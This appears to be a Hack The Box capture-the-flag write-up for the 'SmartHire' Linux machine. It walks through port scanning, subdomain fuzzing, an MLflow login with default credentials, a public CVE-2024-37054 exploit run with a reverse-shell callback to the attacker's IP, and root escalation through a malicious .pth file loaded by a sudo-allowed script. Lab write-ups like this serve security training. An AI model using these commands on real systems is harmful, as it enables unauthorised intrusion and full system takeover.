# SmartHire

<img width="100" height="443" alt="image" src="https://github.com/ty-bradley/HacktheBox/blob/main/Boxes/SmartHire/Images/smlogo.png" />

## Linux - Medium

## User Flag

### TCP Port Scan:

First, we run an Nmap scan on our target IP to identify which TCP ports are open.

`nmap -sC -sV -p- 10.129.XXX.XXX -oN nmap_full.txt`

The results from the scan:

```
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
```

### Open ports:

- **22**/tcp - SSH
- **80**/tcp - HTTP

We then add the target IP to /etc/hosts so that we may access it by hostname:

`echo "10.129.xxx.xxx helix.htb" | sudo tee -a /etc/hosts`

- We look for virtual hosts on our domain using FFuF

```
ffuf -w /usr/share/seclists/Discovery/Web-Content/common.txt \
     -u http://10.129.XXX.XXX/ \
     -H "Host: FUZZ.helix.htb" \
     -ac
```

RESULTS:

```
models                  [Status: 401, Size: 137, Words: 11, Lines: 1, Duration: 106ms]
```

- Login page on the main domain.
- Upon attempting to connect to 'models.smarthire.htb' we are prompted to login.

<img width="400" alt="image" src="https://github.com/ty-bradley/HacktheBox/blob/main/Boxes/SmartHire/Images/sm1" />

-We run ffuf to search for subdomains on the subdomain page:

```
sudo ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-20000.txt -u http://models.smarthire.htb/FUZZ -ac
```

RESULTS:

```
health                  [Status: 200, Size: 2, Words: 1, Lines: 1, Duration: 99ms]
```


- Upon attempting to login, we are given a link to a page to figure out how to authenticate.
- We see the default credentials listed on the page:

```
User: admin
Password: password
```

- We are now logged in as the administrator to the mlflow service.

- Located : `https://github.com/NiteeshPujari/CVE-2024-37054-MLflow-RCE`

- Found: `https://github.com/ben-slates/CVE-2024-37054`

```
# App login + MLflow credentials
python3 poc.py http://smarthire.htb http://models.smarthire.htb 10.10.14.33 4444 \
    --mlflow-creds admin:password \
    --app-username test \
    --app-password test -v
```

<img width="400" alt="image" src="https://github.com/user-attachments/assets/8843beaf-795d-4dff-b5a3-956269b37b87" />


Privilege Escalation to Root
Enumeration
Check sudo -l:

text
User svcweb may run the following commands on smarthire:
    (root) NOPASSWD: /usr/bin/python3.10 /opt/tools/mlflow_ctl/mlflowctl.py *
Inspect the script /opt/tools/mlflow_ctl/mlflowctl.py. It imports plugins from subdirectories of plugins/ using site.addsitedir().

The plugins/dev/ directory is writable by group devs:

text
drwxrwxr-x 2 root devs 4096 May 12 15:22 dev
User svcweb belongs to the devs group (verified with groups).

Exploitation
Create a .pth file in the writable dev directory that spawns a root shell when processed by site.addsitedir():

bash
echo 'import os, pty; os.setuid(0); os.setgid(0); pty.spawn("/bin/bash")' \
     > /opt/tools/mlflow_ctl/plugins/dev/exploit.pth
Execute the allowed sudo command (which triggers the script to load all plugins, including the .pth file):

bash
sudo /usr/bin/python3.10 /opt/tools/mlflow_ctl/mlflowctl.py status
The .pth file is executed as root because the script runs with full privileges. The Python code calls os.setuid(0) and spawns an interactive shell, dropping us into a root shell (#).

<img width="762" height="687" alt="image" src="https://github.com/user-attachments/assets/0832f46a-b961-44f1-a4fd-19a74a352aaf" />
